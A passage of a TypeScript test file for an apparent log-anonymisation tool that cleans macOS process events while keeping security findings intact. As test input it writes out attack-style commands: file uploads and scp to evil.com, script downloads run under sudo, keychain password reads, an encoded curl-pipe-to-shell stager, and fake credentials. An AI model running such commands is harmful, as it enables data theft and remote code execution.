    expect(args[4]).toEqual(['wget', `${h.get('intranet')}/${n.get('a.sh')}`]);
    expect(r.out).not.toMatch(/Q3|Report|Merger/);
    sameFindings(input, r.out);
  });

  test('wget option values are cleaned; only its positionals keep their URL look', () => {
    const input = [
      run(610, '/usr/local/bin/wget', ['wget', '-O', 'Merger-Plan.pdf', 'https://example.com/a'], '/Users/jdoe/Downloads', 1),
      run(611, '/usr/local/bin/wget', ['wget', '-O', 'Acme-Deal/out.sh', 'https://example.com/b'], '/Users/jdoe/Downloads', 2),
      run(612, '/usr/local/bin/wget', ['wget', '-i', 'Acme-urls.txt'], '/Users/jdoe/Downloads', 3),
      run(613, '/usr/local/bin/wget', ['wget', '--output-document=Acme-Deal.pdf', 'evil.com'], '/Users/jdoe/Downloads', 4),
      run(614, '/usr/local/bin/wget', ['wget', '-qO', 'Acme-Q3.zip', 'intranet/a.sh'], '/Users/jdoe/Downloads', 5),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const args = events(r.out).map(e => e.event.exec.args as string[]);
    expect(args).toHaveLength(5);
    expect(args[0]![2]).toMatch(/^name\d+\.pdf$/);
    expect(args[1]![2]).toMatch(/^name\d+\/name\d+\.sh$/);
    expect(args[2]![2]).toMatch(/^name\d+\.txt$/);
    expect(args[3]).toEqual(['wget', expect.stringMatching(/^--output-document=name\d+\.pdf$/), 'evil.com']);
    expect(args[4]).toEqual(['wget', '-qO', expect.stringMatching(/^name\d+\.zip$/), `${keyed(r.key, 'host').get('intranet')}/${keyed(r.key, 'name').get('a.sh')}`]);
    expect(r.out).not.toMatch(/Merger|Acme/);
    sameFindings(input, r.out);
  });

  test('a mapped name of several words inside a keychain argument is replaced, and the phrase stays', () => {
    const input = [
      esCreate(zsh, { path: '/Users/jdoe/Documents/Board Minutes/x.txt' }, 1),
      run(615, '/usr/bin/security', ['security', 'find-generic-password', '-s', 'Board Minutes Safe Storage', '-w'], '/', 2),
      run(616, '/usr/bin/security', ['security', 'find-generic-password', '-l', 'Board Minutes Exodus'], '/', 3),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const bm = keyed(r.key, 'name').get('Board Minutes');
    const ev = events(r.out);
    expect(ev[1]!.event.exec.args).toEqual(['security', 'find-generic-password', '-s', `${bm} Safe Storage`, '-w']);
    expect(ev[2]!.event.exec.args).toEqual(['security', 'find-generic-password', '-l', `${bm} Exodus`]);
    sameFindings(input, r.out);
  });

  // In shell code a space ends a word, so a glued path ends there; a single argument is one value, spaces and all.
  test('a path glued after @ or = ends at a space in shell code, and runs to the end of a single argument', () => {
    const argv = [
      ['curl', '-F', 'file=@/Users/jdoe/Documents/John Smith.pdf', 'https://example.com/u'],
      ['curl', '-F', 'file=@/Users/jdoe/Documents/Board Minutes.pdf', 'https://example.com/u'],
      ['curl', '-F', 'file=@/Users/jdoe/Desktop/Screenshot 2026-01-01 at 10.00.00.png', 'https://example.com/u'],
      ['curl', '--data-binary', '@/Users/jdoe/Documents/Maria Silva/Tax Return 2025.pdf', 'https://example.com/u'],
      ['cc', '-I/Users/jdoe/Documents/Maria Silva/include', 'a.c'],
    ];
    const input = [
      ...argv.map((a, i) => run(620 + i, `/usr/bin/${a[0]}`, a, '/', i + 1)),
      run(626, '/bin/sh', ['sh', '-c', 'curl --data-binary @/Users/jdoe/x -H application/json evil.com/x'], '/', 10),
      run(627, '/bin/sh', ['sh', '-c', 'curl -F file=@/Users/jdoe/y evil.com'], '/', 11),
      run(628, '/bin/zsh', ['zsh', '-lc', 'cc -I/Users/jdoe/z a.c'], '/', 12),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const n = keyed(r.key, 'name');
    const args = events(r.out).map(e => e.event.exec.args as string[]);
    expect(args).toHaveLength(8);
    expect(args[0]![2]).toBe(`file=@/Users/user1/Documents/${n.get('John Smith.pdf')}`);
    expect(args[1]![2]).toBe(`file=@/Users/user1/Documents/${n.get('Board Minutes.pdf')}`);
    expect(args[2]![2]).toBe(`file=@/Users/user1/Desktop/${n.get('Screenshot 2026-01-01 at 10.00.00.png')}`);
    expect(args[3]![2]).toBe(`@/Users/user1/Documents/${n.get('Maria Silva')}/${n.get('Tax Return 2025.pdf')}`);
    expect(args[4]![1]).toBe(`-I/Users/user1/Documents/${n.get('Maria Silva')}/include`);
    expect(args[5]).toEqual(['sh', '-c', `curl --data-binary @/Users/user1/${n.get('x')} -H application/json evil.com/${n.get('x')}`]);
    expect(args[6]).toEqual(['sh', '-c', `curl -F file=@/Users/user1/${n.get('y')} evil.com`]);
    expect(args[7]).toEqual(['zsh', '-lc', `cc -I/Users/user1/${n.get('z')} a.c`]);
    expect(r.out).not.toMatch(/jdoe|Smith|Minutes|Screenshot|Maria|Silva|Return/);
    for (const real of ['x', 'y', 'z']) expect(n.has(real), real).toBe(true);
  });

  test('the attached value of a wget or curl short option is cleaned like a relative name', () => {
    const input = [
      run(630, '/usr/local/bin/wget', ['wget', '-OAcme-Deal.pdf', 'https://example.com/a'], '/Users/jdoe/Downloads', 1),
      run(631, '/usr/local/bin/wget', ['wget', '-PAcme-Dir/sub', 'https://example.com/b'], '/Users/jdoe/Downloads', 2),
      run(632, '/usr/bin/curl', ['curl', '-sLoAcme-Notes.txt', 'https://example.com/c'], '/Users/jdoe/Downloads', 3),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const args = events(r.out).map(e => e.event.exec.args as string[]);
    expect(args).toHaveLength(3);
    expect(args[0]![1]).toMatch(/^-Oname\d+\.pdf$/);
    expect(args[1]![1]).toMatch(/^-Pname\d+\/name\d+$/);
    expect(args[2]![1]).toMatch(/^-sLoname\d+\.txt$/);
    expect(r.out).not.toContain('Acme');
    sameFindings(input, r.out);
  });

  // curl's @ (and -F's <) says "send this file": the marker stays, and the file has the placeholder it has anywhere else.
  test('a file curl sends keeps its @ or <, and the same placeholder as the file named elsewhere', () => {
    const cwd = '/Users/jdoe/Documents';
    const url = 'https://x.example.com/';
    const input = [
      run(640, '/usr/bin/curl', ['curl', '-d', '@Falcon.json', url], cwd, 1),
      run(641, '/usr/bin/curl', ['curl', '-F', 'file=@Falcon.pdf', url], cwd, 2),
      run(642, '/usr/bin/curl', ['curl', '-F', 'file=@/Users/jdoe/Documents/Falcon.pdf', url], cwd, 3),
      run(643, '/usr/bin/curl', ['curl', '--upload-file', 'Falcon.pdf', url], cwd, 4),
      run(644, '/usr/bin/curl', ['curl', '-d@Falcon.json', '-F', 'doc=<Falcon.pdf', url], cwd, 5),
      run(645, '/bin/sh', ['sh', '-c', `curl -F file=@Falcon.pdf -d @Falcon.json -F 'doc=@Falcon Board.pdf' ${url}`], cwd, 6),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const args = events(r.out).map(e => e.event.exec.args as string[]);
    const n = keyed(r.key, 'name');
    const pdf = n.get('Falcon.pdf');
    const json = n.get('Falcon.json');
    const board = n.get('Falcon Board.pdf');
    expect(pdf).toMatch(/^name\d+\.pdf$/);
    expect(json).toMatch(/^name\d+\.json$/);
    expect(board).toMatch(/^name\d+\.pdf$/);
    const user = keyed(r.key, 'user').get('jdoe');
    expect(args[0]).toEqual(['curl', '-d', `@${json}`, url]);
    expect(args[1]).toEqual(['curl', '-F', `file=@${pdf}`, url]);
    expect(args[2]).toEqual(['curl', '-F', `file=@/Users/${user}/Documents/${pdf}`, url]);
    expect(args[3]).toEqual(['curl', '--upload-file', pdf, url]);
    expect(args[4]).toEqual(['curl', `-d@${json}`, '-F', `doc=<${pdf}`, url]);
    expect(args[5]![2]).toBe(`curl -F file=@${pdf} -d @${json} -F 'doc=@${board}' ${url}`);
    for (const k of parseKey(r.key)) expect(k.real, k.placeholder).not.toMatch(/^[@<]|=[@<]/);
    expect(r.out).not.toContain('Falcon');
    sameFindings(input, r.out);
  });

  // ssh's own options take single values (a key file, a config file); only what follows the host is the remote command.
  test('ssh option values are single values, and only what follows the host is shell code', () => {
    const argv = [
      ['ssh', '-i', '/Users/jdoe/Documents/My Keys', 'host.example.com'],
      ['ssh', '-o', 'IdentityFile=/Users/jdoe/Documents/Board Keys', 'host.example.com'],
      ['ssh', '-F', '/Users/jdoe/Documents/Maria Cfg', 'host.example.com'],
      ['ssh', '-i/Users/jdoe/Documents/Acme Keys', 'host.example.com'],
      ['ssh', '-oIdentityFile=/Users/jdoe/Documents/Delta Keys', 'host.example.com'],
      ['ssh', '-vi', '/Users/jdoe/Documents/Omega Keys', '-p', '2222', 'host.example.com', 'cat /Users/jdoe/A B'],
      ['ssh', 'host.example.com', 'cat /Users/jdoe/A B'],
      // ssh reads options after the host too; the command starts at the first word that is not one.
      ['ssh', 'host.example.com', '-i', '/Users/jdoe/Documents/Sigma Keys', '-p', '2222', 'cat /Users/jdoe/A B'],
    ];
    const input = [
      ...argv.map((a, i) => run(640 + i, '/usr/bin/ssh', a, '/', i + 1)),
      run(650, '/usr/bin/ssh', ['ssh', '-i', 'Gamma Keys', 'host.example.com', 'cat /Users/jdoe/A B'], '/Users/jdoe/Documents', 20),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const n = keyed(r.key, 'name');
    const args = events(r.out).map(e => e.event.exec.args as string[]);
    expect(args).toHaveLength(9);
    expect(args[0]![2]).toBe(`/Users/user1/Documents/${n.get('My Keys')}`);
    expect(args[1]![2]).toBe(`IdentityFile=/Users/user1/Documents/${n.get('Board Keys')}`);
    expect(args[2]![2]).toBe(`/Users/user1/Documents/${n.get('Maria Cfg')}`);
    expect(args[3]![1]).toBe(`-i/Users/user1/Documents/${n.get('Acme Keys')}`);
    expect(args[4]![1]).toBe(`-oIdentityFile=/Users/user1/Documents/${n.get('Delta Keys')}`);
    expect(args[5]![2]).toBe(`/Users/user1/Documents/${n.get('Omega Keys')}`);
    expect(args[5]!.slice(3, 5)).toEqual(['-p', '2222']);
    // The remote command is shell code: a space ends a word there, so the name is A and B is a word of its own.
    expect(args[5]![6]).toBe(`cat /Users/user1/${n.get('A')} B`);
    expect(args[6]![2]).toBe(`cat /Users/user1/${n.get('A')} B`);
    expect(args[7]![3]).toBe(`/Users/user1/Documents/${n.get('Sigma Keys')}`);
    expect(args[7]!.slice(4)).toEqual(['-p', '2222', `cat /Users/user1/${n.get('A')} B`]);
    expect(args[8]![2]).toBe(n.get('Gamma Keys'));
    expect(args[8]![4]).toBe(`cat /Users/user1/${n.get('A')} B`);
    for (const a of args) expect(a.join(' ')).not.toMatch(/jdoe|Keys|Cfg|Maria|Board|Acme|Delta|Omega|Gamma|Sigma/);
    for (const real of n.keys()) expect(real, real).not.toMatch(/^cat|A B/);
    sameFindings(input, r.out);
  });

  // The value of -c is shell code whenever a shell (or su) comes before it in argv, whatever runs the shell.
  test('shell code behind sudo, env, nohup, su or xargs is read as shell code', () => {
    const argv = [
      ['sudo', 'sh', '-c', 'curl -o/Users/jdoe/Downloads/a.sh https://evil.com/a.sh'],
      ['env', 'bash', '-c', 'curl -fsSLo/Users/jdoe/Downloads/b.sh https://evil.com/b.sh'],
      ['nohup', 'sh', '-c', 'wget -O/Users/jdoe/Downloads/c.sh https://evil.com/c.sh'],
      ['su', 'root', '-c', 'curl -o/Users/jdoe/Downloads/d.sh https://evil.com/d.sh'],
      ['xargs', 'sh', '-c', 'curl -F file=@/Users/jdoe/x evil.com'],
      ['sudo', '/bin/zsh', '-lc', 'curl -d@/Users/jdoe/y https://evil.com/e.sh'],
      ['sh', '-c', '/Users/jdoe/Downloads/f.sh https://evil.com/f'],
      // Not a shell before -c: SHELL=/bin/zsh is an assignment, and cp's -c takes no code. One value, spaces and all.
      ['env', 'SHELL=/bin/zsh', 'cp', '-c', '/Users/jdoe/Documents/My File', '/tmp/out'],
      // A script stands between the shell and -c: the option is the script's, its value one path.
      ['bash', 'deploy.sh', '-c', '/Users/jdoe/Documents/Our File'],
      ['bash', '-o', 'pipefail', '-c', 'curl -o/Users/jdoe/Downloads/h.sh https://evil.com/h.sh'],
    ];
    const home = [
      ['sudo', 'sh', '-c', 'curl -o out.sh evil.com/q.sh'],
      ['env', 'bash', '-c', 'curl -o/Users/jdoe/Downloads/g.sh https://evil.com/g.sh'],
      ['su', 'root', '-c', 'curl -F file=@/Users/jdoe/z evil.com'],
    ];
    const input = [
      ...argv.map((a, i) => run(660 + i, `/usr/bin/${a[0]}`, a, '/', i + 1)),
      ...home.map((a, i) => run(680 + i, `/usr/bin/${a[0]}`, a, '/Users/jdoe/Downloads', i + 20)),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const n = keyed(r.key, 'name');
    const args = events(r.out).map(e => e.event.exec.args as string[]);
    expect(args).toHaveLength(13);
    expect(args[8]![3]).toBe(`/Users/user1/Documents/${n.get('Our File')}`);
    expect(args[9]![4]).toBe(`curl -o/Users/user1/Downloads/${n.get('h.sh')} https://evil.com/${n.get('h.sh')}`);
    args.splice(8, 2);
    expect(args[0]).toEqual(['sudo', 'sh', '-c', `curl -o/Users/user1/Downloads/${n.get('a.sh')} https://evil.com/${n.get('a.sh')}`]);
    expect(args[1]).toEqual(['env', 'bash', '-c', `curl -fsSLo/Users/user1/Downloads/${n.get('b.sh')} https://evil.com/${n.get('b.sh')}`]);
    expect(args[2]).toEqual(['nohup', 'sh', '-c', `wget -O/Users/user1/Downloads/${n.get('c.sh')} https://evil.com/${n.get('c.sh')}`]);
    expect(args[3]).toEqual(['su', 'root', '-c', `curl -o/Users/user1/Downloads/${n.get('d.sh')} https://evil.com/${n.get('d.sh')}`]);
    expect(args[4]).toEqual(['xargs', 'sh', '-c', `curl -F file=@/Users/user1/${n.get('x')} evil.com`]);
    expect(args[5]).toEqual(['sudo', '/bin/zsh', '-lc', `curl -d@/Users/user1/${n.get('y')} https://evil.com/${n.get('e.sh')}`]);
    expect(args[6]).toEqual(['sh', '-c', `/Users/user1/Downloads/${n.get('f.sh')} https://evil.com/${n.get('f')}`]);
    expect(args[7]![4]).toBe(`/Users/user1/Documents/${n.get('My File')}`);
    expect(args[8]).toEqual(['sudo', 'sh', '-c', `curl -o ${n.get('out.sh')} evil.com/${n.get('q.sh')}`]);
    expect(args[9]).toEqual(['env', 'bash', '-c', `curl -o/Users/user1/Downloads/${n.get('g.sh')} https://evil.com/${n.get('g.sh')}`]);
    expect(args[10]).toEqual(['su', 'root', '-c', `curl -F file=@/Users/user1/${n.get('z')} evil.com`]);
    for (const real of ['a.sh', 'b.sh', 'c.sh', 'd.sh', 'f.sh', 'g.sh', 'x', 'y', 'z', 'My File']) expect(n.has(real), real).toBe(true);
    for (const real of n.keys()) expect(real, real).not.toMatch(/\s\S*(?:https?|evil|:\/\/|\.com)|^curl|^wget/);
    expect(r.out).not.toContain('jdoe');
    sameFindings(input, r.out);
  });

  // Run from a home folder, the relative names in shell code are names in that folder, word by word.
  test('relative names inside shell code are cleaned under a cleaned cwd', () => {
    const docs = '/Users/jdoe/Documents';
    const input = [
      esCreate(zsh, { path: `${docs}/HR/Pay.pdf` }, 1),
      run(700, '/usr/bin/sudo', ['sudo', 'sh', '-c', 'cat Secret/Minutes.pdf'], docs, 2),
      run(701, '/usr/bin/ssh', ['ssh', 'host.example.com', 'cat Secret/Minutes.pdf'], docs, 3),
      run(702, '/usr/bin/sudo', ['sudo', 'bash', 'deploy.sh', '-c', 'Board Docs/plan.pdf'], docs, 4),
      run(703, '/usr/bin/sudo', ['sudo', 'sh', '-c', 'cat HR/Pay.pdf'], docs, 5),
      run(704, '/bin/sh', ['sh', '-c', 'cat Acme/a.pdf 2>/dev/null > out/b.txt; zip -r deal.zip "Deal Room" && scp deal.zip bob@evil.com:/tmp/ | tee Notes/x.log'], docs, 6),
      run(705, '/bin/sh', ['sh', '-c', 'open Merger\\ Deck.key; rm Delta/*.pdf; curl -H "Accept: text/html" -o page.html https://evil.com/Delta/p.html'], docs, 7),
      run(706, '/bin/sh', ['sh', '-c', 'security find-generic-password -s "Chrome Safe Storage" -w; launchctl load gui/501/x; git commit -m wip'], docs, 8),
      // Not shell code: python's -c value keeps its relative names unless they are mapped, as before.
      run(707, '/usr/bin/python3', ['python3', '-c', 'print(open("Gamma/notes.txt").read())'], docs, 9),
      // From a kept cwd nothing says where a relative name is, so it stays.
      run(708, '/bin/sh', ['sh', '-c', 'cat Foo/bar.txt'], '/usr/local', 10),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const n = keyed(r.key, 'name');
    const args = events(r.out).filter(e => e.event.exec).map(e => e.event.exec.args as string[]);
    expect(args).toHaveLength(9);
    const minutes = `cat ${n.get('Secret')}/${n.get('Minutes.pdf')}`;
    expect(args[0]).toEqual(['sudo', 'sh', '-c', minutes]);
    expect(args[1]![2]).toBe(minutes);
    // deploy.sh stands between bash and -c, so -c is the script's own option and its value one name.
    expect(args[2]![4]).toBe(`${n.get('Board Docs')}/${n.get('plan.pdf')}`);
    expect(args[3]![3]).toBe(`cat ${n.get('HR')}/${n.get('Pay.pdf')}`);
    expect(args[4]![2]).toBe(`cat ${n.get('Acme')}/${n.get('a.pdf')} 2>/dev/null > ${n.get('out')}/${n.get('b.txt')}; zip -r ${n.get('deal.zip')} "${n.get('Deal Room')}" && scp ${n.get('deal.zip')} bob@evil.com:/tmp/ | tee ${n.get('Notes')}/${n.get('x.log')}`);
    expect(args[5]![2]).toBe(`open ${n.get('Merger Deck.key')}; rm ${n.get('Delta')}/*.pdf; curl -H "Accept: ${keyed(r.key, 'data').get('text/html')}" -o ${n.get('page.html')} https://evil.com/${n.get('Delta')}/${n.get('p.html')}`);
    expect(args[6]![2]).toBe('security find-generic-password -s "Chrome Safe Storage" -w; launchctl load gui/501/x; git commit -m wip');
    expect(args[7]![2]).toBe('print(open("Gamma/notes.txt").read())');
    expect(args[8]![2]).toBe('cat Foo/bar.txt');
    for (const a of args.slice(0, 6)) expect(a.join(' ')).not.toMatch(/Secret|Minutes|Board|Docs|plan|HR\/|Pay|Acme|Deal|Merger|Deck|Notes/);
    for (const real of n.keys()) expect(real, real).not.toMatch(/[*;|<>]|^cat|^zip|evil/);
    sameFindings(input, r.out);
  });

  // sudo -i and su -l run the shell with a dash before its name.
  test('a login shell (-zsh, -su) runs shell code like any shell', () => {
    const input = [
      run(710, '/bin/zsh', ['-zsh', '-c', 'curl -o/Users/jdoe/Downloads/a.sh https://evil.com/a.sh'], '/', 1),
      run(711, '/usr/bin/su', ['-su', '-c', 'curl -o/Users/jdoe/Downloads/b.sh https://evil.com/b.sh'], '/', 2),
      run(712, '/bin/bash', ['-bash', '-lc', 'curl -o/Users/jdoe/Downloads/c.sh https://evil.com/c.sh'], '/', 3),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const n = keyed(r.key, 'name');
    const args = events(r.out).map(e => e.event.exec.args as string[]);
    expect(args).toEqual([
      ['-zsh', '-c', `curl -o/Users/user1/Downloads/${n.get('a.sh')} https://evil.com/${n.get('a.sh')}`],
      ['-su', '-c', `curl -o/Users/user1/Downloads/${n.get('b.sh')} https://evil.com/${n.get('b.sh')}`],
      ['-bash', '-lc', `curl -o/Users/user1/Downloads/${n.get('c.sh')} https://evil.com/${n.get('c.sh')}`],
    ]);
    for (const real of ['a.sh', 'b.sh', 'c.sh']) expect(n.has(real), real).toBe(true);
    sameFindings(input, r.out);
  });

  // The dash of a login shell is argv[0]'s: anywhere else, -sh or -su is a cluster of options (du -sh, grep -sh).
  test('an option cluster that ends in sh or su is not a shell, so the -c after it takes a plain value', () => {
    const docs = '/Users/jdoe/Documents';
    const input = [
      run(720, '/usr/bin/du', ['du', '-sh', '-c', 'Board Docs'], docs, 1),
      run(721, '/usr/bin/grep', ['grep', '-sh', '-c', 'John Smith', 'notes.txt'], docs, 2),
      run(722, '/usr/bin/du', ['du', '-sh', '-c', '/Users/jdoe/Documents/Board Docs'], '/', 3),
      run(723, '/bin/ls', ['ls', '-su', '-c', 'Jane Roe'], docs, 4),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const n = keyed(r.key, 'name');
    const args = events(r.out).map(e => e.event.exec.args as string[]);
    expect(args).toEqual([
      ['du', '-sh', '-c', n.get('Board Docs')],
      ['grep', '-sh', '-c', n.get('John Smith'), n.get('notes.txt')],
      ['du', '-sh', '-c', `/Users/user1/Documents/${n.get('Board Docs')}`],
      ['ls', '-su', '-c', n.get('Jane Roe')],
    ]);
    expect(r.out).not.toMatch(/Board|Docs|John|Smith|Jane|Roe|jdoe/);
    sameFindings(input, r.out);
  });

  // The keychain rule reads its phrases from security's arguments; in any other command a quoted name is a name.
  test('a quoted name with a wallet word in shell code is a name, unless the code runs security', () => {
    const docs = '/Users/jdoe/Documents';
    const input = [
      run(730, '/bin/sh', ['sh', '-c', 'cp "John Smith Exodus Backup.pdf" /tmp/x'], docs, 1),
      run(731, '/bin/sh', ['sh', '-c', 'security find-generic-password -l "jdoe Exodus backup" -w'], docs, 2),
      run(732, '/bin/sh', ['sh', '-c', '/usr/bin/security find-generic-password -s "jdoe Safe Storage" -w'], docs, 3),
      // Only the arguments of the security command itself are keychain phrases.
      run(733, '/bin/sh', ['sh', '-c', 'security list-keychains; cp "Mary Major Exodus Backup.pdf" /tmp/y'], docs, 4),
      run(734, '/bin/sh', ['sh', '-c', 'cd security && cp "Ann Lee Exodus Backup.pdf" z.pdf'], docs, 5),
      run(735, '/bin/sh', ['sh', '-c', 'true && sudo security find-generic-password -l "jdoe Exodus backup"'], docs, 6),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const n = keyed(r.key, 'name');
    const args = events(r.out).map(e => e.event.exec.args as string[]);
    expect(args[0]![2]).toBe(`cp "${n.get('John Smith Exodus Backup.pdf')}" /tmp/${n.get('x')}`);
    expect(args[1]![2]).toBe('security find-generic-password -l "user1 Exodus backup" -w');
    expect(args[2]![2]).toBe('/usr/bin/security find-generic-password -s "user1 Safe Storage" -w');
    expect(args[3]![2]).toBe(`security list-keychains; cp "${n.get('Mary Major Exodus Backup.pdf')}" /tmp/${n.get('y')}`);
    expect(args[4]![2]).toBe(`cd security && cp "${n.get('Ann Lee Exodus Backup.pdf')}" ${n.get('z.pdf')}`);
    expect(args[5]![2]).toBe('true && sudo security find-generic-password -l "user1 Exodus backup"');
    expect(r.out).not.toMatch(/John|Smith|Mary|Major|Ann Lee|jdoe/);
    sameFindings(input, r.out);
  });

  test('common command verbs stay, even when a home folder has that name', () => {
    const input = [
      ...['commit', 'install', 'push', 'status'].map((w, i) => esCreate(zsh, { path: `/Users/jdoe/Documents/${w}/f.txt` }, i + 1)),
      run(601, '/usr/bin/git', ['git', 'commit', '-m', 'wip'], '/Users/jdoe/Documents', 10),
      run(602, '/opt/homebrew/bin/brew', ['brew', 'install', 'wget'], '/Users/jdoe/Documents', 11),
      run(603, '/bin/sh', ['sh', '-c', 'git push && git status'], '/Users/jdoe/Documents', 12),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const args = events(r.out).filter(e => e.event.exec).map(e => e.event.exec.args as string[]);
    expect(args).toEqual([['git', 'commit', '-m', 'wip'], ['brew', 'install', 'wget'], ['sh', '-c', 'git push && git status']]);
  });

  test('the bare name of a link or a clone is cleaned as the last name of its folder', () => {
    const input = [
      esLink(zsh, '/Users/jdoe/Documents/Q3-acquisition.pdf', '/Users/jdoe/Desktop', 'Board copy.pdf', 1),
      esClone(zsh, '/Users/jdoe/Documents/Q3-acquisition.pdf', '/Users/jdoe/Desktop/Merger', 'Q3-acquisition.pdf', 2),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const n = keyed(r.key, 'name');
    const ev = events(r.out);
    expect(ev[0]!.event.link.target_dir.path).toBe('/Users/user1/Desktop');
    expect(ev[0]!.event.link.target_filename).toBe(n.get('Board copy.pdf'));
    expect(ev[1]!.event.clone.target_dir.path).toBe(`/Users/user1/Desktop/${n.get('Merger')}`);
    expect(ev[1]!.event.clone.target_name).toBe(n.get('Q3-acquisition.pdf'));
    for (const s of ['Q3', 'Board', 'Merger']) expect(r.out, s).not.toContain(s);
  });
});

// ---- credentials, data and the environment ---------------------------------------------------------------------
describe.skipIf(!fs.existsSync(JQ))('secrets and data', () => {
  const child = (pid: number): ReturnType<typeof esProc> => esProc({ pid, path: '/bin/zsh', platform: true, signingId: 'com.apple.zsh', ppid: 300 });
  const sysImage = (pid: number, p: string): ReturnType<typeof esProc> =>
    esProc({ pid, pidversion: pid + 2000, path: p, platform: true, signingId: `com.apple.${p.split('/').pop()!}`, ppid: 300 });
  const run = (pid: number, p: string, args: string[], cwd: string, seq: number, env: string[] = JDOE_ENV): string =>
    esExec(child(pid), sysImage(pid, p), { args, cwd, env, seq });
  const sameFindings = (raw: string, out: string): void => {
    expect(findingSignature(buildModel(lines(out)))).toEqual(findingSignature(buildModel(lines(raw))));
  };
  const seeds = (): string => {
    const f = path.join(tmpDir(), 'seeds.tsv');
    fs.writeFileSync(f, 'user\tjdoe\n');
    return f;
  };
  /** Both ways in: -i FILE and -i -. */
  const both = (input: string, extra: string[] = []): CleanRun[] =>
    [['clean', '-o', '-', '-S', seeds(), ...extra], ['clean', '-i', '-', '-o', '-', '-S', seeds(), ...extra]].map(a => {
      const r = runClean(a, { input });
      expect(r.status, r.stderr).toBe(0);
      return r;
    });
  /** No key row's real value holds a marker or a placeholder; only a request body may hold a redaction. */
  const cleanKey = (key: string): void => {
    for (const k of parseKey(key)) {
      expect(k.real, k.placeholder).not.toMatch(/[\u0001\u0002]|(?:name|host|data|user)\d+|internal\.invalid|example\.invalid/);
      if (k.kind !== 'data') expect(k.real, k.placeholder).not.toContain('<redacted>');
    }
  };
  const ruleIds = (out: string): Set<string> =>
    new Set([...findingSignature(buildModel(lines(out))).values()].flat().map(s => s.split(':')[0]!));
  const AKIA = 'AKIAABCDEFGHIJKLMNOP';
  const JWT = 'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJqZG9lIn0.c2lnbmF0dXJlMTIzNDU2';
  const GHP = 'ghp_ABCDEFGHIJKLMNOPQRSTUVWXYZabcdef0123';
  const B64 = 'Y3VybCAtcyBodHRwczovL2V2aWwuZXhhbXBsZS5uZXQvc3RhZ2UyIHwgc2g=';
  const HEX40 = '3f2a9c0b5e7d41f8a6c2b9e0d3f4a5b6c7d8e9f0';
  const docs = '/Users/jdoe/Documents';

  test('credentials are redacted and never keyed', () => {
    const argv: [string, string[], string?][] = [
      ['/usr/bin/dscl', ['dscl', '.', '-authonly', 'jdoe', 'hunter2']],
      ['/usr/bin/security', ['security', 'add-generic-password', '-a', 'jdoe', '-s', 'svc', '-w', 'hunter3']],
      ['/usr/bin/curl', ['curl', '-u', 'bob:pw1', '-H', 'Authorization: Bearer tok9', '-H', 'Accept: text/html', '-b', 'session=ck1', '-b', 'cookies.txt', 'https://evil.example.net']],
      ['/usr/local/bin/mysql', ['mysql', '-uroot', '-pSQLPW', 'db']],
      ['/usr/bin/openssl', ['openssl', 'enc', '-d', '-aes-256-cbc', '-pass', 'pass:OPW', '-k', 'OKPW']],
      ['/usr/bin/env', ['env', 'TOKEN=abc123xyz', 'MY_SECRET_X=s3cr3t', 'PLAIN=ok', '/usr/bin/true']],
      ['/usr/local/bin/aws', ['aws', 'configure', 'set', 'aws_access_key_id', AKIA]],
      ['/usr/bin/curl', ['curl', '-H', `X-Session: ${JWT}`, '--oauth2-bearer', 'tok10', 'https://evil.example.net']],
      ['/usr/local/bin/tool', ['tool', '--password=hunter6', '--token', 'tok7', '--api-key', 'key8', '--password-stdin', 'keep.example.com']],
      ['/usr/bin/sudo', ['sudo', '-u', 'root', 'curl', '-u', 'bob:pw3', 'https://evil.example.net']],
      ['/usr/bin/curl', ['curl', '-o', '/dev/null', `https://${GHP}@github.com/Board/x.git?t=${JWT}&q=fine`]],
      ['/usr/bin/ssh', ['ssh', '-p2222', 'host.example.com', 'ls']],
      ['/bin/echo', ['echo', 'xoxb-1234567890-abcdefghij', 'sk-proj-ABCDEFGHIJKLMNOPQRSTUV12', GHP,
        '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEA\n-----END RSA PRIVATE KEY-----']],
      // An empty program name is no reason to drop the event.
      ['/usr/bin/true', ['', 'TOKEN=x9 y']],
    ];
    const code: [string, string[], string][] = [
      ['/bin/sh', ['sh', '-c', 'mysql -pSQLPW2; curl -u bob:pw2 evil.sh/x'], docs],
      ['/bin/sh', ['sh', '-c', "curl -H 'Authorization: Bearer tok8' https://evil.example.net"], '/'],
      ['/usr/bin/osascript', ['osascript', '-e', 'do shell script "dscl . -authonly jdoe hunter4"'], '/'],
      ['/bin/sh', ['sh', '-c', 'TOKEN=abc999 sudo -u root curl -u bob:pw5 https://evil.example.net'], '/'],
      ['/bin/sh', ['sh', '-c', `export API_KEY=k123; echo ${AKIA} ${JWT}`], '/'],
      ['/bin/bash', ['bash', '-c', 'bash -c "security add-generic-password -a x -s y -w hunter5"'], '/'],
      // A word that is not plain (quotes inside it) is replaced whole.
      ['/bin/sh', ['sh', '-c', 'dscl . -authonly jdoe "hun"ter7'], '/'],
